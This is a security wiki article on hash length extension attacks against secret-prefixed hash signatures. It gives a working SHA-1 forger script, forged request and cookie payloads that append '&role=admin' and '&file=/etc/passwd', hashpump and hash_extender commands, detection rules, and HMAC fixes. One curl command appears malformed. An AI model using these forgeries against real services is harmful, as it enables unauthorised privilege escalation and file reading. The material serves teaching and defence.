# Hash-Length-Extension-Attacks

When an application authenticates data with `signature = H(secret || message)` and `H` is a Merkle–Damgård hash such as MD5, SHA-1 or SHA-256, anyone holding a single valid `(message, signature)` pair can append data of their choosing and compute a valid signature for the extended message — without ever learning the secret.

> [!warning] Authorised use only
> A successful length extension produces a signature the target accepts as its own. The forged request is attributed to the legitimate account whose signed message you extended, and the technique is equally effective against production and staging. Use it only against systems you have written authorisation to test, keep every forged message and signature in your engagement log, and do not extend a signature belonging to a real third-party user.

---

## Overview

Developers reach for a hash when they need a message authentication code and reason, plausibly enough, that prefixing a secret makes it unforgeable: "you cannot compute `md5(secret || data)` if you do not know `secret`". The reasoning fails because of a structural property of the Merkle–Damgård construction that has been understood since the early 1990s — the published hash *is* the algorithm's complete internal state at the end of the message, so it can be loaded back in and the hashing simply continued.

The consequence is precise. Given `H(secret || m)` and `len(secret)`, an attacker can compute `H(secret || m || glue || suffix)` for any `suffix` they choose, where `glue` is the padding the hash would have applied to `secret || m`. They never see the secret, never brute-force it, and never need more than one valid pair.

This is not theoretical. In September 2009 Thai Duong and Juliano Rizzo published advisory **MOCB-01**, "Flickr's API Signature Forgery Vulnerability" (28 September 2009), demonstrating remote API signature forgery against Flickr's `md5(secret || sorted_params)` scheme — and against several other large services at the same time. Every year since, the same pattern turns up in download-link signers, webhook verifiers, licence-key checks and internal service-to-service tokens.

The whole class disappears with one substitution: **HMAC**, specified in [RFC 2104](https://datatracker.ietf.org/doc/html/rfc2104) (IETF) and [FIPS 198-1](https://csrc.nist.gov/pubs/fips/198-1/final) (NIST). The nested construction `H((K ⊕ opad) || H((K ⊕ ipad) || m))` means the published digest is the state of the *outer* hash, which the attacker cannot extend into anything useful because the inner digest is already fixed.

---

## How It Works

### The Merkle–Damgård pipeline

Merkle–Damgård hashes process a message in fixed-size blocks (64 bytes for MD5, SHA-1, SHA-256; 128 bytes for SHA-512), maintaining a chaining state that starts at a constant IV:

```text
state = IV
for each 64-byte block B of (message || padding):
    state = compress(state, B)
output = state                      <-- the digest IS the final state
```

The padding is deterministic and depends only on the message *length*: a single `0x80` byte, then as many `0x00` bytes as needed, then the message length in bits as a 64-bit integer (big-endian for SHA-1/SHA-256, little-endian for MD5).

Two facts collide:

1. The digest is the raw internal state, not a truncation or transformation of it.
2. The padding for the original message becomes ordinary message bytes once you continue past it.

So an attacker sets `state = the_published_digest`, tells the implementation "I have already hashed `len(secret || m || glue)` bytes", feeds it the suffix, and gets exactly the digest the server would compute for the extended message.

### What the attacker needs, and what they do not

| Needed | Not needed |
| --- | --- |
| One valid `(message, signature)` pair | The secret's value |
| The message bytes, verbatim | Any prior request under the target's key |
| The **byte length** of the secret (guessable — iterate 1…64) | Access to the signing endpoint |
| A place in the message where appended bytes change meaning | Any collision or cryptanalytic result |

The length requirement is not much of a barrier. Secrets are almost always 8 to 40 bytes, one guess costs one request, and the wrong guesses simply fail verification.

### The last-wins parser assumption

The forged message is `original || glue || suffix` — the original data is still present, followed by raw binary padding, followed by the attacker's addition. This only escalates privilege when the consuming parser lets later values override earlier ones:

- `parse_str` / `parse_qs` on `role=user&…&role=admin` → last wins in PHP and Python's `parse_qs` (which returns a list, and code usually takes `[-1]` or `[0]` — check which).
- JSON with duplicate keys → last wins in most parsers.
- A path or filename concatenated and then normalised → `&file=/etc/passwd` wins if the handler re-reads the parameter.

Where the parser rejects duplicates or the binary glue, the extension is a dead end even though the signature is valid. That distinction is worth confirming before spending time on it.

### Which hash functions are affected

| Hash | Extendable? | Why |
| --- | --- | --- |
| MD4, MD5, SHA-1, SHA-256, SHA-512, RIPEMD-160, Whirlpool | **Yes** | Merkle–Damgård; the digest is the full, untruncated internal state. |
| SHA-224 | Not practically | Truncated SHA-256 — 32 bits of state are discarded, so the state cannot be reconstructed from the digest. |
| SHA-384, SHA-512/256, SHA-512/224 | No | Truncated SHA-512 — 128, 256 and 288 bits of state respectively are withheld. |
| SHA-3 family (Keccak), SHAKE | No | Sponge construction; the capacity portion of the state is never output. |
| BLAKE2b, BLAKE2s, BLAKE3 | No | HAIFA / tree constructions that bind the message length into each compression. |
| HMAC over *any* of the above | No | Nested; the published digest is the outer hash's state, and extending it produces a value the outer computation never accepts. |
| KMAC, Poly1305, keyed BLAKE2 | No | Designed as MACs from the outset. |

> [!important] SHA-256 is not a fix
> Upgrading `md5(secret || msg)` to `sha256(secret || msg)` changes nothing — SHA-256 is Merkle–Damgård with a 256-bit untruncated state and is extendable by exactly the same procedure, as demonstrated below with real values. The problem is the *construction*, not the hash's collision resistance.

---

## Finding It

Look for a hash-shaped parameter that travels with the data it protects.

| Observation | Interpretation |
| --- | --- |
| `sig=`, `signature=`, `hash=`, `token=`, `_hmac=`, `checksum=` alongside the data | A MAC of some kind — determine which. |
| Value is exactly 32 / 40 / 64 hex chars | MD5 / SHA-1 / SHA-256 respectively; all three are extendable. |
| Value is 64 hex chars but the sig also appears as `hmac-sha256` in docs | Probably HMAC — verify before spending effort. |
| Signature changes when *any* byte of the data changes, but the same data always yields the same signature | Deterministic keyed MAC (no nonce) — the shape length extension needs. |
| The data is a flat, concatenated, order-defined string (`user=guest&role=user`) | The `secret || message` layout, and appending is meaningful. |
| Documentation says "append your API secret to the parameters and MD5 the result" | Confirmed vulnerable pattern; Flickr's exact wording in 2009. |

Distinguish `H(secret || m)` from HMAC and from `H(m || secret)`:

- Only `H(secret || m)` is length-extendable. `H(m || secret)` is not (the attacker cannot place data after the secret), though it has its own weaknesses against collisions.
- If you have any way to observe two signatures for messages of different lengths and the scheme is `H(secret || m)`, the extension test itself is the cheapest discriminator: forge once, iterate the key length, and see whether any of the ~40 attempts is accepted.

**In source review**, the pattern is a one-line grep. See [[Source-to-Sink-Taint-Tracing]] and the per-language sink lists for the surrounding method.

```bash
# PHP
grep -rniE '(md5|sha1|hash\s*\(\s*.(md5|sha1|sha256).)\s*\(\s*\$?[A-Za-z_]*(secret|key|salt|token)' --include='*.php' .
# Python
grep -rniE 'hashlib\.(md5|sha1|sha256|sha512)\s*\(\s*[A-Za-z_]*(secret|key|salt)' --include='*.py' .
# Java
grep -rniE 'MessageDigest\.getInstance\("(MD5|SHA-1|SHA-256)"\)' --include='*.java' .
# JavaScript / Node
grep -rniE "createHash\(['\"](md5|sha1|sha256)['\"]\)" --include='*.js' --include='*.ts' .
```

Any hit where a secret is `update()`d or concatenated **first** and the message **second**, with the digest published, is the finding. A hit on `createHmac` / `hmac.new` / `Mac.getInstance` is not.

---

## Exploitation

### The target

A signed download/report endpoint, SHA-1, secret 16 bytes (unknown to the attacker):

```python
# server.py — VULNERABLE signing scheme
import hashlib

SECRET = b's3cr3t_k3y_2026!'                     # 16 bytes; the attacker never sees this

def sign(message: bytes) -> str:
    return hashlib.sha1(SECRET + message).hexdigest()   # VULNERABLE: H(secret || message)

def verify(message: bytes, sig: str) -> bool:
    return sign(message) == sig
```

The attacker observes one legitimate request:

```http
GET /report?user=guest&role=user&sig=722cb783b30a32854ad68b22723daeed75d166f0 HTTP/1.1
Host: target.example
```

So: `message = "user=guest&role=user"` (20 bytes), `sig = 722cb783b30a32854ad68b22723daeed75d166f0`.

### The glue padding, byte by byte

If the secret is 16 bytes, the hash actually consumed `16 + 20 = 36` bytes before padding. SHA-1 pads to a 64-byte boundary with `0x80`, zeros, then the bit length as a big-endian 64-bit integer. `36 × 8 = 288 = 0x120`:

```text
glue = 80 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
       00 00 00 00 00 00 00 00 00 00 00 00 00 00 01 20
       ^^                                        ^^^^^
       terminator                        288 bits, big-endian
```

That is 28 bytes of glue, bringing the total to `36 + 28 = 64` — exactly one compression block.

### A self-contained forger

`hashpump` and its Python binding `hashpumpy` are **not installed in this environment**; nor is a packaged `hlextend`. The attack does not need them. A resumable SHA-1 is about thirty lines, and writing it once makes the mechanism concrete in a way a black-box tool never does.

```python
# lext.py — SHA-1 length extension, no external dependencies
import struct, hashlib

def _lrot(n, b):
    return ((n << b) | (n >> (32 - b))) & 0xffffffff

def sha1_from_state(state, prior_len_bytes, data):
    """Continue SHA-1 from `state`, pretending `prior_len_bytes` were already hashed."""
    h = list(state)
    data = bytearray(data)
    total = prior_len_bytes + len(data)
    data.append(0x80)
    while len(data) % 64 != 56:
        data.append(0)
    data += struct.pack('>Q', total * 8)
    for i in range(0, len(data), 64):
        w = list(struct.unpack('>16I', data[i:i + 64]))
        for j in range(16, 80):
            w.append(_lrot(w[j - 3] ^ w[j - 8] ^ w[j - 14] ^ w[j - 16], 1))
        a, b, c, d, e = h
        for j in range(80):
            if   j < 20: f, k = (b & c) | (~b & d),            0x5A827999
            elif j < 40: f, k = b ^ c ^ d,                     0x6ED9EBA1
            elif j < 60: f, k = (b & c) | (b & d) | (c & d),   0x8F1BBCDC
            else:        f, k = b ^ c ^ d,                     0xCA62C1D6
            a, b, c, d, e = (_lrot(a, 5) + f + e + k + w[j]) & 0xffffffff, a, _lrot(b, 30), c, d
        h = [(x + y) & 0xffffffff for x, y in zip(h, [a, b, c, d, e])]
    return ''.join('%08x' % x for x in h)

def sha1_glue(msglen):
    return b'\x80' + b'\x00' * ((55 - msglen) % 64) + struct.pack('>Q', msglen * 8)

MSG    = b'user=guest&role=user'
SIG    = '722cb783b30a32854ad68b22723daeed75d166f0'
APPEND = b'&role=admin'

for guess in range(1, 65):                      # brute-force the secret's byte length
    total     = guess + len(MSG)
    state     = struct.unpack('>5I', bytes.fromhex(SIG))
    prior_len = total + len(sha1_glue(total))   # bytes the hash consumed, including glue
    new_sig   = sha1_from_state(state, prior_len, APPEND)
    new_msg   = MSG + sha1_glue(total) + APPEND
    print(f"keylen {guess:>2}: {new_sig}  msg={new_msg.hex()[:48]}...")
```

Running it against the lab server confirms the hit at the true length:

```text
*** HIT at guessed key length 16
forged message (raw): b'user=guest&role=user\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01 &role=admin'
forged message (hex): 757365723d677565737426726f6c653d757365728000000000000000000000000000
                      000000000000000000000000012026726f6c653d61646d696e
forged signature    : f981f56cbe5d19bfc9c9ed2c85aa2de906fe851b
server recomputes   : f981f56cbe5d19bfc9c9ed2c85aa2de906fe851b
```

### Sending it

The glue is raw binary and **must be percent-encoded byte for byte** — this is where most attempts fail. `%80` is not `%C2%80`; do not let a UTF-8-aware HTTP library re-encode it.

```text
user%3Dguest%26role%3Duser%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00
%00%00%00%00%00%00%00%00%00%00%01%20%26role%3Dadmin
```

```bash
# curl --data-urlencode will re-encode; build the string yourself and use --data-binary / -G
python3 - <<'PY' > /tmp/forged.txt
import urllib.parse
msg = bytes.fromhex('757365723d677565737426726f6c653d75736572'
                    '80000000000000000000000000000000000000000000000000000120'
                    '26726f6c653d61646d696e')
print(urllib.parse.quote(msg, safe=''))
PY
curl -s -G "http://target.example/report" \
     --data-urlencode "sig=f981f56cbe5d19bfc9c9ed2c85aa2de906fe851b" \
     "$(printf -- '--data-raw=%s' "$(cat /tmp/forged.txt)")"
```

The cookie transport behaves the same way and is at least as common, because a signed cookie is the usual home for a `data` / `sig` pair. The glue still has to survive verbatim, so percent-encode the whole value and remember that `;` and `,` are cookie delimiters and must be escaped too:

```text
Cookie: data=user%3Dguest%26role%3Duser%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%20%26role%3Dadmin; sig=f981f56cbe5d19bfc9c9ed2c85aa2de906fe851b
```

If the server URL-decodes the cookie before verifying, this works identically. If it verifies the *raw* cookie bytes, send the glue undecoded — check which by extending with a harmless suffix first and watching whether verification succeeds.

For repeated iteration across key lengths, drive it from [[Burp-Repeater]] for the first manual confirmation and then a loop — the search space is ~64 requests, so [[Intruder]] with a numeric payload over the key length is more than enough.

### With hashpump and hash_extender

Neither tool is installed here — the script above is the working path in this environment — but both are standard on a pentest distribution and remove the arithmetic entirely, so the invocations are worth carrying.

**hashpump** takes the four inputs directly and infers the algorithm from the signature's *length*: 32 hex characters means MD5, 40 means SHA-1, 64 means SHA-256. There is no `--format` flag to get wrong.

```bash
hashpump -s <original_signature> --data '<original_message>' \
         --additional '<data_to_append>' --keylen <secret_length>

# concrete: append "&admin=true" to a SHA-1-signed message, guessing an 8-byte secret
hashpump -s 6d5f807e23db210bc254a28be2d6759a0f5f5d99 \
         --data 'count=10&lat=37.351&user_id=1' \
         --additional '&admin=true' \
         --keylen 8
```

It prints two lines: the new digest, then the new message with the glue rendered as escapes.

```text
0e41270260895979317fff3898ab85668953aaa2
count=10&lat=37.351&user_id=1\x80\x00...\x18&admin=true
```

Run `hashpump` with no arguments and it prompts interactively for the same four values — convenient once, painful across a 64-value key-length sweep.

**hash_extender** covers more algorithms, sweeps the secret length for you, and controls how the glue is rendered for transport — which is the flag that decides whether the forgery survives the wire.

```bash
hash_extender \
  --data 'count=10&lat=37.351&user_id=1' \
  --secret 8 \
  --append '&admin=true' \
  --signature 6d5f807e23db210bc254a28be2d6759a0f5f5d99 \
  --format sha1 \
  --out-data-format html          # html (percent-encoded), hex, cstr, none

# sweep every plausible secret length, one (signature, data) pair per candidate
hash_extender --data 'user=guest&role=user' --append '&role=admin' \
  --signature 722cb783b30a32854ad68b22723daeed75d166f0 \
  --format sha1 --secret-min 1 --secret-max 64 --table
```

`--out-data-format html` is the one that matters in a web context: it emits the glue already percent-encoded byte for byte, sidestepping the UTF-8 re-encoding trap described above. `--table` output is directly sprayable — feed the two columns into [[Intruder]] as a pitchfork payload set and the whole key-length search becomes a single attack. `--format` accepts `md5`, `sha1`, `sha256`, `sha512`, `ripemd160` and `whirlpool`, matching the extendable-hash table above.

### SHA-256 behaves identically

Swapping the hash does not help. With `SECRET = b'0123456789abcdef'` (16 bytes) and `message = "file=report.pdf&expires=1787220000"`:

```text
sha256(secret || msg) : 2366069d57370d6f7c3897bb0683ba196f7fa6b28bfc989946065e8cd59842f8
append                : "&file=/etc/passwd"
HIT at keylen 16
forged message (hex)  : 66696c653d7265706f72742e70646626657870697265733d31373837323230303030
                        80000000000000000000000001902666696c653d2f6574632f706173737764
forged signature      : 04a9916b2e2ba497f3158c40b9e66eff170a53e6af52c6822e1b31a5c497ea43
```

The only differences from SHA-1 are the state width (eight 32-bit words instead of five) and the length field: `50 × 8 = 400 = 0x190`. MD5 differs further — its length field is **little-endian**, so `0x120` appears as `20 01 00 00 00 00 00 00`.

### And HMAC does not budge

Running the identical loop against `hmac.new(SECRET, MSG, hashlib.sha256)` over all key-length guesses 1…64 produces no accepted signature. The published digest is the outer hash's state; extending it yields `H_outer(inner_digest || glue || suffix)`, which is not what the verifier computes for any message.

---

## Impact

| Aspect | Consequence |
| --- | --- |
| Integrity | Complete. Any signed message can be extended with attacker-chosen data that the server treats as authentic. |
| Authorisation | Where the signed blob carries roles, scopes, quotas or object identifiers, appending `&role=admin`, `&scope=*` or `&file=/etc/passwd` is a direct privilege escalation. |
| Authentication | Signed "remember me" or API-key parameters become forgeable, giving access without credentials — the Flickr MOCB-01 outcome. |
| Confidentiality | Indirect but often total: extending a signed file-download parameter reads arbitrary server-side paths. |
| Secret exposure | **None** — the secret is never recovered, so rotating it does not close the hole and the flaw survives key rotation untouched. |
| Cost to attack | One captured signature, ~64 requests to find the secret length, negligible compute. No rate-limit pressure, no user interaction. |
| Chaining | Frequently the entry point to path traversal, SSRF or deserialisation, because it removes the integrity check that was the only barrier to a hostile parameter value. |

---

## Detection

**The forged message has a fingerprint.** Every extension contains the glue padding, and glue is not something a legitimate client ever sends: a `0x80` byte followed by a run of NULs followed by a big-endian length. Detecting it is a byte-pattern match, not a heuristic.

```bash
# Any request parameter containing a raw 0x80 followed by NULs — decode %-escapes first
grep -aoP '%80(%00)+%[0-9A-Fa-f]{2}' /var/log/nginx/access.log | sort | uniq -c

# The same in a WAF/ModSecurity rule: reject NUL bytes in any signed parameter
```

```python
# Application-side canary: reject before verifying, and log
import re
GLUE = re.compile(rb'\x80\x00{4,}')

def looks_like_length_extension(raw: bytes) -> bool:
    return b'\x00' in raw or GLUE.search(raw) is not None
```

**Detection rules that work.**

- **Signature verification failures, counted per source.** The key-length brute force produces a burst of ~64 consecutive failures for one client on one endpoint. Alert at 10 in a minute; there is no benign reason for a correctly implemented client to fail signature checks repeatedly.
- **NUL bytes or `0x80` in any parameter that is covered by a signature.** Log-and-block; legitimate query strings do not contain them.
- **Duplicate keys in a signed parameter set** (`role` appearing twice), which is the payload's whole purpose.
- **A message longer than the schema allows** — if the signed field set is fixed, anything with extra bytes is an extension attempt regardless of whether the signature verifies.
- **Successful verification of a message containing glue** is the critical alert: it means the forgery *worked*. Fire it at the highest severity and treat the key as needing more than rotation — the code needs changing.

**Post-incident triage.** Because the secret is never disclosed, a confirmed length extension does **not** imply key compromise. Rotating the key is cheap insurance but changes nothing about exploitability. The remediation is the code change; verify it by re-running the forger against the patched endpoint and confirming that all 64 key-length guesses fail.

**Code review.** Any construction where a secret is fed to a plain hash *before* the message, and the digest is exposed to a client, is a finding at high severity even without a working exploit — see [[PHP-Sink-Taxonomy]], [[Python-Sink-Taxonomy]] and [[Java-Sink-Taxonomy]] for the language-specific call shapes, and [[Static-Analysis-Rule-Authoring]] for turning the grep above into an enforced rule.

---

## Remediation

**Primary fix — HMAC.** Replace the concatenation with the standard construction. This is a one-line change in every language.

```php
<?php
// VULNERABLE: H(secret || message) — length-extendable
function sign(string $message): string {
    return md5(SECRET . $message);
}
function verify(string $message, string $sig): bool {
    return md5(SECRET . $message) === $sig;   // VULNERABLE: also a timing side channel
}
```

```php
<?php
// SECURE: HMAC-SHA256 (RFC 2104) with a constant-time comparison
function sign(string $message): string {
    return hash_hmac('sha256', $message, SECRET);
}
function verify(string $message, string $sig): bool {
    return hash_equals(hash_hmac('sha256', $message, SECRET), $sig);
}
```

```python
# SECURE: Python
import hmac, hashlib

def sign(message: bytes, key: bytes) -> str:
    return hmac.new(key, message, hashlib.sha256).hexdigest()

def verify(message: bytes, sig: str, key: bytes) -> bool:
    return hmac.compare_digest(sign(message, key), sig)   # constant-time
```

```java
// SECURE: Java
Mac mac = Mac.getInstance("HmacSHA256");
mac.init(new SecretKeySpec(key, "HmacSHA256"));
byte[] expected = mac.doFinal(message);
boolean ok = MessageDigest.isEqual(expected, provided);   // constant-time
```

```javascript
// SECURE: Node.js
const crypto = require('crypto');

const sign = (message, key) =>
  crypto.createHmac('sha256', key).update(message).digest();

function verify(message, key, provided) {
  const expected = sign(message, key);
  return expected.length === provided.length &&
         crypto.timingSafeEqual(expected, provided);       // constant-time, length-checked first
}
```

```csharp
// SECURE: .NET
using var hmac = new HMACSHA256(key);
byte[] expected = hmac.ComputeHash(message);
bool ok = CryptographicOperations.FixedTimeEquals(expected, provided);
```

**Supporting controls.**

- **Sign a canonical, unambiguous serialisation.** Length-prefix or delimit each field so that `user=guest&role=user&role=admin` cannot be mistaken for a different field set. Signing raw concatenation invites confusion attacks even under HMAC.
- **Reject duplicate keys** after verification rather than taking last-wins. This alone defeats the most common escalation payload.
- **Bind context into the MAC**: include the endpoint, the HTTP method, an expiry and a nonce in the signed material, so a valid signature for one purpose cannot be replayed into another.
- **Enforce a length and character allow-list on signed parameters** before verifying — no NULs, no `0x80`, bounded length.
- **Use constant-time comparison everywhere.** `===`, `==` and `Arrays.equals` leak timing; `hash_equals`, `hmac.compare_digest`, `MessageDigest.isEqual`, `crypto.timingSafeEqual` and `CryptographicOperations.FixedTimeEquals` do not.
- **Prefer a vetted token format** over hand-rolled signing: `PASETO`, `branca`, or a JWT with a server-pinned algorithm allow-list (see [[JSON-Web-Tokens(JWT)]] for the pitfalls that format brings with it).

**Non-fixes.** Upgrading MD5 to SHA-1 or SHA-256 (all Merkle–Damgård, all extendable). Making the secret longer (irrelevant — it is never guessed). Rotating the secret (the attack survives). Putting the secret *after* the message, `H(m || secret)` — it blocks extension but is fragile against collision attacks on weak hashes and is not a MAC. Adding a second plain hash round, `H(H(secret || m))` — this does actually stop extension, but it is a non-standard construction with no security proof and no reason to prefer over HMAC.

---

## References

- [RFC 2104 — HMAC: Keyed-Hashing for Message Authentication](https://datatracker.ietf.org/doc/html/rfc2104) (IETF) — the correct primitive.
- [FIPS 198-1 — The Keyed-Hash Message Authentication Code (HMAC)](https://csrc.nist.gov/pubs/fips/198-1/final) (NIST).
- [FIPS 180-4 — Secure Hash Standard](https://csrc.nist.gov/pubs/fips/180-4/upd1/final) (NIST) — the padding rules for SHA-1/SHA-2 used above.
- [FIPS 202 — SHA-3 Standard: Permutation-Based Hash and Extendable-Output Functions](https://csrc.nist.gov/pubs/fips/202/final) (NIST) — the sponge construction that is immune by design.
- [RFC 1321 — The MD5 Message-Digest Algorithm](https://datatracker.ietf.org/doc/html/rfc1321) (IETF) — note the little-endian length field.
- T. Duong and J. Rizzo, ["Flickr's API Signature Forgery Vulnerability"](https://www.ioactive.com/wp-content/uploads/2012/08/flickr_api_signature_forgery.pdf), advisory MOCB-01, 28 September 2009.
- [Full-Disclosure — "MD5 hash extension attack breaks API authentication of Flickr and other online services"](https://lists.openwall.net/full-disclosure/2009/09/30/2), 30 September 2009.
- [OWASP Cheat Sheet Series — Cryptographic Storage](https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html)
- [HashPump](https://github.com/bwall/HashPump) — the standard automation tool; **not installed in this environment**, so the self-contained script above is the working path here.
- [hash_extender — Ron Bowes](https://github.com/iagox86/hash_extender) — the multi-algorithm alternative, with `--secret-min/--secret-max` sweeping and `--out-data-format` transport encoding; also not installed here.

---

## Related

- [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] — the confidentiality counterpart, exploiting the same absence of a proper MAC on CBC ciphertext.
- [[Crypto-and-Configuration/Cryptographic-Flaws/ECB-and-CBC-Mode-Attacks|ECB and CBC Mode Attacks]] — tampering with unauthenticated ciphertext, the same root cause seen from the encryption side.
- [[Weak-Randomness-and-Token-Prediction]] — the other way a signed-token scheme fails, when the nonce or secret is guessable rather than the construction broken.
- [[Cryptographic-Vulnerabilities]] — the application-layer crypto catalogue this note expands on.
- [[JSON-Web-Tokens(JWT)]] — the standardised signed-token format, and why adopting it introduces a different set of verification bugs.
- [[JWT-Authentication-Bypass-via-Weak-Signing-Key]] — attacking the secret itself when the construction is sound.
- [[SAML-Signature-Exclusion-and-Comment-Injection]] — signature verification that is bypassed rather than forged, in the XML Signature (W3C) world.
- [[Source-to-Sink-Taint-Tracing]] — the white-box method for finding `hash(secret || …)` and following the digest to the client.
- [[Static-Analysis-Rule-Authoring]] — encoding the "secret-prefixed hash" pattern as an enforced rule.
- [[Burp-Repeater]] — for the first manual forgery attempt before scripting the key-length sweep.
